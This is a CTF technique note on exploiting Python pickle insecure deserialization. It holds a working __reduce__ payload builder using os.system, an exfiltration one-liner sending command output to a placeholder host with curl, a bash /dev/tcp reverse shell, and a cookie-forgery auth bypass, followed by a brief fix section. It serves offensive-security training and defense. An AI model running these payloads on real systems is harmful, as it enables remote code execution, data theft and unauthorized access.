# Python `pickle` Insecure Deserialization — Technique Note

A deep-dive companion to the "Deserialization" and "Python security" rows in `web.md` /
`misc.md`. For **authorized CTF practice only** (see the scope check in SKILL.md).

## When to suspect it
Any time attacker-controlled bytes reach `pickle.loads()` / `cPickle.loads()` /
`pickle.load()` — a cookie, request body, upload, query param, cache entry, or message queue.
Tells: a base64 blob in a cookie, `import pickle` in provided source, a value the app
round-trips through the client. **`pickle.loads()` on untrusted input is RCE by design.**

## Why it works
During unpickling, pickle rebuilds objects by calling `obj.__reduce__()`, which returns
`(callable, args)`; pickle then executes `callable(*args)`. An attacker controls both, so
unpickling runs arbitrary code. No memory corruption, no bypass needed — it is the feature.

## Building a payload (safe locally)
`pickle.dumps()` only *serializes* the `__reduce__` tuple — it does NOT run the callable.
The code executes only when the **target** calls `loads()`. So building is safe; never
`loads()` untrusted data yourself.

```python
import pickle, base64
class P:
    def __reduce__(self):
        import os
        return (os.system, ("id",))          # runs on the server during loads()
payload = base64.b64encode(pickle.dumps(P())).decode()
```
Common callables: `os.system`, `os.popen`, `builtins.eval`, `builtins.exec`,
`subprocess.check_output`. All are picklable by reference.

Inspect a payload's opcodes WITHOUT executing it: `python3 -c "import pickletools,base64;
pickletools.dis(base64.b64decode(open('p.b64').read()))"`.

## Getting output back (exfil channels)
`os.system` output goes to the server's stdout, not to you. Pick a channel:
1. **Make `loads()` RETURN the output.** `__reduce__` returns `(callable, args)` and the
   *result* becomes the deserialized object. If the app then renders/echoes that object,
   you get output for free. Use `eval` with an expression that returns a value, e.g.
   `return (eval, ("__import__('os').popen('CMD').read()",))`. If the app requires a
   specific type (e.g. a `list`), return that type: `...read().splitlines()`.
2. **Out-of-band.** `curl http://YOUR_HOST/$(cmd|base64)`, or DNS exfil — when nothing is
   echoed back.
3. **Reverse shell.** `os.system("bash -c 'bash -i >& /dev/tcp/IP/PORT 0>&1'")` with a
   listener. Most general, needs inbound connectivity.

## Auth-bypass variant (no RCE needed)
If the app unpickles a cookie and trusts the *value* as identity
(`if user == 'admin': ...`), just forge it: `base64(pickle.dumps('admin'))`. Always take the
cheapest sufficient attack before reaching for full RCE. (Worked example:
`writeups/ctfroom-enhanced-flask.md`.)

## Defense (for the write-up's fix note)
Never unpickle untrusted data. Use a data-only format (JSON) and authenticate it with an
HMAC / `itsdangerous`; put session state server-side, not in a client cookie.

## Tools
`pickle`, `pickletools` (static opcode view), `base64`, Python `requests`/`urllib`.
